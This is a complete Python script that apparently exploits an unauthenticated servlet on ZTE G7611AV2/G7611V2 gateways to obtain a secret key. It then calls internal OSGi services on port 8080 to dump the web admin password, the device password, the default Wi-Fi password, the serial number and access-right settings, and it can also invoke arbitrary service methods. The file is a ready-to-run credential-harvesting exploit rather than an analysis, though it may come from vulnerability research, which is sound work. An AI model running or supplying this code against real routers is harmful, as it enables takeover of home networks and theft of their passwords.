#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Call the ZTE G7611AV2/G7611V2 appcore OSGi servlets on port 8080.

Two servlets matter:
    /appcore/servletPermission          (no auth) -> secretKey + gateway MAC
    /appcore/apiFunction/<domain>/<Svc>  (Mac + SecretKey headers)

The body carries `parameter.methodList`, a list of {methodName: [args]}.
Argument type mapping in the generic invoker:
    numeric string -> int, "true"/"false" -> Boolean, JSON array -> String[],
    "bundleContext" -> BundleContext, anything else -> String.

Usage:
    python appcore_apifunc_test.py --host 192.168.1.1 \
        --mac 54:78:F0:20:0D:48 --sn ZTEGDC1C0486 \
        --key 6453E16C31E78527DA0A57FF65319B93
    # arbitrary call:
    python appcore_apifunc_test.py --host ... --mac ... --sn ... --key ... \
        --domain lanservices --service WlanSecretQueryService \
        --method getWLANSSIDPassword --args '[1]'
"""
import argparse
import json
import urllib.error
import urllib.request

DEFAULT_TESTS = [
    ('commservices', 'DeviceSecretInfoQueryService', 'getDeviceDefaultWebPassword', []),
    ('commservices', 'DeviceSecretInfoQueryService', 'getDevicePassword', []),
    ('commservices', 'DeviceSecretInfoQueryService', 'getDeviceDefaultSSID1Password', []),
    ('commservices', 'DeviceSecretInfoQueryService', 'getDeviceSerialNumber', []),
    ('commservices', 'DeviceAccessRightQueryService', 'getHTTPRightInfo', []),
    ('commservices', 'DeviceAccessRightQueryService', 'getFTPRightInfo', []),
    ('commservices', 'DeviceAccessRightQueryService', 'getSambaRightInfo', []),
    ('commservices', 'DeviceInfoQueryService', 'getDeviceInfo', []),
]


def call(base, mac, sn, key, domain, service, method, args, timeout=10):
    url = base + '/appcore/apiFunction/%s/%s' % (domain, service)
    body = {
        'mac': mac, 'sn': sn, 'type': '', 'osgiName': '', 'userId': '', 'seqId': '1',
        'parameter': {'methodList': [{method: args}]},
    }
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, headers={
        'Mac': mac, 'SecretKey': key, 'Content-Type': 'application/json'})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--host', default='192.168.1.1')
    ap.add_argument('--port', type=int, default=8080)
    ap.add_argument('--mac', required=True, help='gateway MAC from /appcore/servletPermission')
    ap.add_argument('--sn', required=True, help='serial number, e.g. ZTEGDC1C0486')
    ap.add_argument('--key', required=True, help='secretKey from /appcore/servletPermission')
    ap.add_argument('--domain', help='call one method instead of the built-in probe list')
    ap.add_argument('--service')
    ap.add_argument('--method')
    ap.add_argument('--args', default='[]', help='JSON array of method arguments')
    ap.add_argument('--timeout', type=float, default=10)
    args = ap.parse_args()

    base = 'http://%s:%d' % (args.host, args.port)
    if args.domain:
        if not (args.service and args.method):
            raise SystemExit('--domain requires --service and --method')
        tests = [(args.domain, args.service, args.method, json.loads(args.args))]
    else:
        tests = DEFAULT_TESTS

    for dom, svc, method, margs in tests:
        st, body = call(base, args.mac, args.sn, args.key, dom, svc, method, margs, args.timeout)
        print('==', svc, method)
        print('  status', st, 'len', len(body))
        print('  ', body[:600].replace('\n', ' '))


if __name__ == '__main__':
    main()
